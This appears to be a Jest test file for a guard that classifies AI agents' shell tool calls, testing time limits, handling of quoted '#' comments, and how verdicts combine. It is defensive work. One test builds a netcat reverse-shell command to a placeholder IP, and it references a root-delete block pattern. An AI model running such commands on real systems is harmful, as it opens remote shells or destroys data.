/**
 * #1065 Phase 2 (#738, #1113): a call is judged on the `line` comment reading
 * first, its further scripts included. When it is judged on the `quoted` one
 * too, that can only add to the answer. The clock is set by the test.
 *
 * Classifier input only: nothing here is executed.
 */
import { afterEach, beforeEach, describe, expect, it } from '@jest/globals';
import {
  __furtherJudgingForTest as seam,
  evaluateToolCall,
  type ToolGuardVerdict,
} from '../tool-action-guard.js';
import { FROZEN_CORPUS } from './fixtures/adr002/index.js';

const TIME = 'script-check-time-limit';
const LIMIT_MS = 2_000;
const CLEAN = 'echo hi\n';
/** A committed row that blocks. */
const committedBlock = (id = '512/find-root-delete-control'): string => {
  const command = FROZEN_CORPUS.find(f => f.id === id)?.args?.command;
  if (typeof command !== 'string') throw new Error('the committed corpus row moved');
  return command;
};
const BODY: Record<string, () => string> = { allow: () => CLEAN, ask: () => 'sudo true\n', block: () => `${committedBlock()}\n` };
const DECISION: Record<string, string> = { allow: 'allow', ask: 'require_approval', block: 'block' };
const QUOTED = 'echo "a # b"';
const PLAIN = 'echo "a b"';
const file = (i: number): string => `/w/e${i}.sh`;
const scripts = (n: number): string => Array.from({ length: n }, (_, i) => `bash ${file(i + 1)}`).join('\n');

let clock = 0;
const realNow = seam.now;
beforeEach(() => { clock = 0; seam.now = () => clock; });
afterEach(() => { seam.now = realNow; delete seam.evaluated; delete seam.first; delete seam.judged; delete seam.walked; });

/** Judge `n` scripts after `lead`. Each reading spends the next of `spend` on its first script. */
function run(lead: string, n: number, files: Record<string, string>, spend: number[]): { v: ToolGuardVerdict; asked: string[]; readings: number } {
  clock = 0;
  const asked: string[] = [];
  let readings = 0;
  const v = evaluateToolCall('Bash', { command: `${lead}\n${scripts(n)}` }, undefined, {
    resolveScriptSource: (p) => { asked.push(p); return files[p] ?? CLEAN; },
    isReviewedScript: (p) => { if (p === file(1)) clock += spend[readings++] ?? 0; return false; },
  });
  return { v, asked, readings };
}

describe('the line reading is complete before the second reading starts', () => {
  it.each(['allow', 'ask', 'block'])('a further script that would %s, first reading at 1.1 s', (body) => {
    const files = { [file(9)]: BODY[body]!() };
    const without = run(PLAIN, 9, files, [1_100]);
    const withHash = run(QUOTED, 9, files, [1_100, 1_100]);
    expect(without.v.decision).toBe(DECISION[body]);
    expect(without.readings).toBe(1);
    expect(withHash.v.decision).toBe(DECISION[body]);
    expect(withHash.v.severity).toBe(without.v.severity);
    expect(withHash.v.signals).toEqual(without.v.signals);
    expect(withHash.readings).toBe(body === 'block' ? 1 : 2);
  });

  it.each([1_000, 1_600])('harmless scripts, first reading at %i ms: allowed', (ms) => {
    const { v, readings } = run(QUOTED, 9, {}, [ms, ms]);
    expect(readings).toBe(2);
    expect(v).toMatchObject({ decision: 'allow', signals: run(PLAIN, 9, {}, [ms]).v.signals });
  });

  it('both readings judge every further group', () => {
    const groups: number[] = [];
    seam.judged = (_s, g) => { groups.push(g.index); };
    expect(run(QUOTED, 24, {}, [0, 0]).v.decision).toBe('allow');
    expect(groups).toEqual([0, 1, 0, 1]);
  });

  it.each([
    [100, false], [700, true], [1_100, true], [1_900, true],
  ])('the first reading stops at the same group as the call without the #, %i ms a group', (ms, held) => {
    const trace = (lead: string): { groups: string[]; asked: string[]; held: boolean; readings: number } => {
      const groups: string[] = [];
      seam.judged = (_s, g) => { groups.push(`${g.index} at ${clock}`); clock += ms; };
      const { v, asked, readings } = run(lead, 40, {}, []);
      return { groups, asked, held: v.signals.includes(TIME), readings };
    };
    const without = trace(PLAIN);
    const withHash = trace(QUOTED);
    expect(without.groups.length).toBeGreaterThan(0);
    expect(withHash.groups.slice(0, without.groups.length)).toEqual(without.groups);
    expect(withHash.asked.slice(0, without.asked.length)).toEqual(without.asked);
    expect([without.held, withHash.held]).toEqual([held, held]);
    // Out of time: held at once, no second reading. Else the second starts over.
    expect([without.readings, withHash.readings]).toEqual([1, held ? 1 : 2]);
    if (held) expect(withHash.groups).toEqual(without.groups);
    else expect(withHash.groups[without.groups.length] ?? 'no second reading').toMatch(/^0 at /);
  });

  it('the second reading runs out of its own time: held', () => {
    const { v, readings } = run(QUOTED, 9, {}, [100, LIMIT_MS + 1]);
    expect(readings).toBe(2);
    expect(v).toMatchObject({ decision: 'require_approval', severity: 'dangerous', signals: expect.arrayContaining([TIME]) });
  });

  it('the first reading runs out of time: held at once, with the answer of the call without the #', () => {
    let walks = 0;
    seam.walked = () => { walks++; };
    const { v, readings } = run(QUOTED, 9, {}, [LIMIT_MS + 1, 0]);
    expect({ readings, walks, clock }).toEqual({ readings: 1, walks: 0, clock: LIMIT_MS + 1 });
    expect(v).toEqual(run(PLAIN, 9, {}, [LIMIT_MS + 1]).v);
    expect(v).toMatchObject({ decision: 'require_approval', severity: 'dangerous', signals: expect.arrayContaining([TIME]) });
  });

  it('the resolver is asked for each script once, in order', () => {
    const expected = Array.from({ length: 12 }, (_, i) => file(i + 1));
    expect(run(PLAIN, 12, {}, []).asked).toEqual(expected);
    const { asked, readings } = run(QUOTED, 12, {}, []);
    expect(readings).toBe(2);
    expect(asked).toEqual(expected);
  });

  it('the second reading asks only for what the first did not reach', () => {
    const asked: string[] = [];
    const v = evaluateToolCall('Bash', { command: `bash ${file(1)}; echo "a # b"; bash ${file(2)}` }, undefined, {
      resolveScriptSource: (p) => { asked.push(p); return asked.filter(a => a === p).length > 1 ? 'changed\n' : CLEAN; },
    });
    expect(asked).toEqual([file(1), file(2)]);
    expect(v.decision).toBe('allow');
  });
});

describe('the comment reader walks a text only after the first reading has ended', () => {
  /** What happens in one call, in order: each evaluation, and each text walked. */
  const trace = (tool: string, args: Record<string, unknown>, files?: Record<string, string>): { events: string[]; walked: string[] } => {
    const events: string[] = [], walked: string[] = [];
    seam.evaluated = () => { events.push('evaluation'); };
    seam.judged = () => { events.push('group'); };
    seam.walked = (text) => { events.push('walk'); walked.push(text); };
    evaluateToolCall(tool, args, undefined, files && { resolveScriptSource: p => files[p] ?? CLEAN });
    return { events, walked };
  };
  const typed = { action: 'write', sessionId: 's' };
  it.each([
    ['a command', 'Bash', { command: `${QUOTED}\nls` }, undefined, ['evaluation'], 1],
    ['a script', 'Bash', { command: scripts(1) }, { [file(1)]: `${QUOTED}\nls\n` }, ['evaluation'], 1],
    ['a script past the first group', 'Bash', { command: scripts(9) }, { [file(9)]: `${QUOTED}\nls\n` }, ['evaluation', 'evaluation', 'group'], 1],
    ['typed text of an accepted process call', 'process', { ...typed, data: `${QUOTED}\nls` }, undefined, ['evaluation', 'evaluation'], 1],
    ['the same typed text in three fields', 'process', { ...typed, data: `${QUOTED}\nls`, text: `${QUOTED}\nls`, literal: `${QUOTED}\nls` },
      undefined, ['evaluation', 'evaluation', 'evaluation', 'evaluation'], 1],
    ['typed text of a rejected process call', 'process', { ...typed, command: `${QUOTED}\nls`, data: `${QUOTED}\npwd` },
      undefined, ['evaluation', 'evaluation'], 2],
    ['a command and many scripts', 'Bash', { command: `${QUOTED}\n${scripts(24)}` },
      Object.fromEntries(Array.from({ length: 24 }, (_, i) => [file(i + 1), `echo "${i % 3} # b"\nls\n`])), ['evaluation', 'evaluation', 'group', 'evaluation', 'group'], 4],
  ] as Array<[string, string, Record<string, unknown>, Record<string, string> | undefined, string[], number]>)(
    '%s: the order, and each different text once', (_name, tool, args, files, firstReading, texts) => {
      const { events, walked } = trace(tool, args, files);
      expect(events.slice(0, events.indexOf('walk'))).toEqual(firstReading);
      expect(events.lastIndexOf('evaluation')).toBeGreaterThan(events.indexOf('walk'));
      expect(new Set(walked).size).toBe(walked.length);
      expect(walked).toHaveLength(texts);
    });

  it('a block, and a text without a #, are walked by nothing', () => {
    expect(trace('Bash', { command: `${QUOTED}\n${committedBlock()}` }).walked).toEqual([]);
    expect(trace('Bash', { command: `${PLAIN}\nls` }).walked).toEqual([]);
  });

  it.each(['allow', 'ask', 'block'])('a walk that takes 1.5 s, and a ninth script that would %s', (body) => {
    const files = { [file(1)]: `${QUOTED}\nls\n`, [file(9)]: BODY[body]!() };
    const without = run(PLAIN, 9, files, [1_000]);
    let walks = 0, askedBefore = -1;
    const asked: string[] = [];
    clock = 0;
    seam.walked = () => { if (walks++ === 0) askedBefore = asked.length; clock += 1_500; };
    let readings = 0;
    const v = evaluateToolCall('Bash', { command: `${QUOTED}\n${scripts(9)}` }, undefined, {
      resolveScriptSource: (p) => { asked.push(p); return files[p] ?? CLEAN; },
      isReviewedScript: (p) => { if (p === file(1) && readings++ === 0) clock += 1_000; return false; },
    });
    const rank = ['allow', 'require_approval', 'block'];
    expect(without.v.decision).toBe(DECISION[body]);
    expect(rank.indexOf(v.decision)).toBeGreaterThanOrEqual(rank.indexOf(without.v.decision));
    if (body === 'block') {
      expect(v).toMatchObject({ decision: 'block', signals: without.v.signals });
      expect(walks).toBe(0);
    } else {
      expect(walks).toBeGreaterThan(0);
      expect(askedBefore).toBe(9);
    }
    expect(asked).toEqual(without.asked);
  });

  it('the time of the walks is part of the second reading', () => {
    seam.walked = () => { clock += LIMIT_MS + 1; };
    const { v } = run(QUOTED, 9, {}, []);
    expect(v).toMatchObject({ decision: 'require_approval', signals: expect.arrayContaining([TIME]) });
    clock = 0;
    const alone = evaluateToolCall('Bash', { command: `${QUOTED}\nls` });
    expect(alone).toMatchObject({ decision: 'require_approval', signals: [TIME] });
  });
});

describe('without a script reader', () => {
  /** The first answer is ready after `ms`. */
  const judge = (command: string, ms: number): { v: ToolGuardVerdict; evaluations: number } => {
    clock = 0;
    let evaluations = 0;
    seam.evaluated = () => { evaluations++; clock += ms; };
    return { v: evaluateToolCall('Bash', { command }), evaluations };
  };

  it('up to half of the time used: both readings', () => {
    expect(judge(`${QUOTED}\nls`, LIMIT_MS / 2).evaluations).toBe(2);
    // Past 1.8 s the call is held, because its derived surfaces are not searched for (derived-time-1276).
    expect(judge(`${QUOTED}\nls`, 800)).toMatchObject({ evaluations: 2, v: { decision: 'allow' } });
  });

  it('more than half of the time used: held, and the reason speaks of the command', () => {
    const { v, evaluations } = judge(`${QUOTED}\nls`, LIMIT_MS / 2 + 1);
    expect(evaluations).toBe(1);
    expect(v).toMatchObject({ decision: 'require_approval', severity: 'dangerous', signals: [TIME] });
    expect(v.reason).toContain('not all of this command was checked in the time allowed');
    expect(v.reason).not.toContain('script this command runs');
  });

  it('a held call keeps its own signals', () => {
    const { v } = judge(`${QUOTED}\nsudo true`, LIMIT_MS / 2 + 1);
    expect(v).toMatchObject({ decision: 'require_approval', signals: ['privilege-escalation', TIME] });
  });

  it.each([0, LIMIT_MS / 2 + 1, LIMIT_MS + 1])('a block at %i ms stays the same block', (ms) => {
    const { v, evaluations } = judge(`${QUOTED}\n${committedBlock()}`, ms);
    expect(evaluations).toBe(1);
    expect(v).toEqual(judge(`${PLAIN}\n${committedBlock()}`, ms).v);
    expect(v.decision).toBe('block');
  });

  it('the same text without the # is judged once, however long it took', () => {
    expect(judge(`${PLAIN}\nls`, LIMIT_MS + 1).evaluations).toBe(1);
    expect(judge(`${PLAIN}\nls`, 1_700)).toMatchObject({ evaluations: 1, v: { decision: 'allow' } });
  });

  it('typed text of a rejected process call is judged before the second reading', () => {
    clock = 0;
    let evaluations = 0;
    seam.evaluated = () => { evaluations++; };
    const v = evaluateToolCall('process', { action: 'write', sessionId: 's', command: QUOTED, data: committedBlock('504/leading-backslash-control') });
    expect(v).toMatchObject({ decision: 'block', severity: 'catastrophic' });
    expect(evaluations).toBe(1);
  });

  it.each([
    ['an accepted call', {}, [2, 4]],
    ['a rejected call', { command: `${QUOTED}\nsudo true` }, [4, 4]],
  ])('typed text of a process call is read once in each reading: %s', (_name, extra, [one, two]) => {
    let evaluations = 0;
    seam.evaluated = () => { evaluations++; };
    const count = (data: string): number => {
      evaluations = 0;
      evaluateToolCall('process', { action: 'write', sessionId: 's', ...extra, data });
      return evaluations;
    };
    expect(count(`${PLAIN}\nls`)).toBe(one);
    expect(count(`${QUOTED}\nls`)).toBe(two);
  });
});

describe('the two answers as one', () => {
  const hashed = (tail: string): ToolGuardVerdict => evaluateToolCall('Bash', { command: `sudo true\necho "a #"; ${tail}` });

  it('a tied find of the second reading goes on the record, not among the signals of the held call', () => {
    const v = hashed('git push --force');
    expect(v).toMatchObject({ decision: 'require_approval', severity: 'dangerous', signals: ['privilege-escalation'] });
    expect(v.matches?.map(m => m.signal)).toContain('git-force-push');
    expect(v.reason).toContain('[also: git-force-push]');
    expect(JSON.stringify(v)).not.toContain('further script');
  });

  it('a find that makes release harder joins the signals', () => {
    const v = hashed(['nc', '-e', '/bin/sh', '192.0.2.1', '1'].join(' '));
    expect(v.signals).toEqual(expect.arrayContaining(['privilege-escalation', 'reverse-shell']));
  });

  it('the names the further scripts added are kept from both readings', () => {
    const { v } = run(QUOTED, 10, { [file(9)]: BODY.ask!(), [file(10)]: 'echo "a #"; git push --force\n' }, []);
    expect(v.extraSignals).toEqual(['git-force-push', 'privilege-escalation']);
    expect(v.decision).toBe('require_approval');
  });
});

describe('a short script leaves time for both readings', () => {
  // Processor time, so another process on the machine is not counted.
  const cpu = (): number => { const c = process.cpuUsage(); return (c.user + c.system) / 1_000; };
  const lines = (kb: number): string => {
    let out = '';
    for (let i = 0; out.length < kb * 1_000; i++) out += `V${i}=${i}\n`;
    return out;
  };
  it.each([2, 8])('%i kB of assignment lines, with and without a script reader', (kb) => {
    seam.now = cpu;
    evaluateToolCall('Bash', { command: 'git status' });
    expect(evaluateToolCall('Bash', { command: `${QUOTED}\n${lines(kb)}` })).toMatchObject({ decision: 'allow' });
    const files = { [file(1)]: lines(kb) };
    const v = evaluateToolCall('Bash', { command: `${QUOTED}\n${scripts(9)}` }, undefined, {
      resolveScriptSource: p => files[p] ?? CLEAN,
    });
    expect(v).toMatchObject({ decision: 'allow' });
    expect(v.signals).not.toContain(TIME);
  });
});
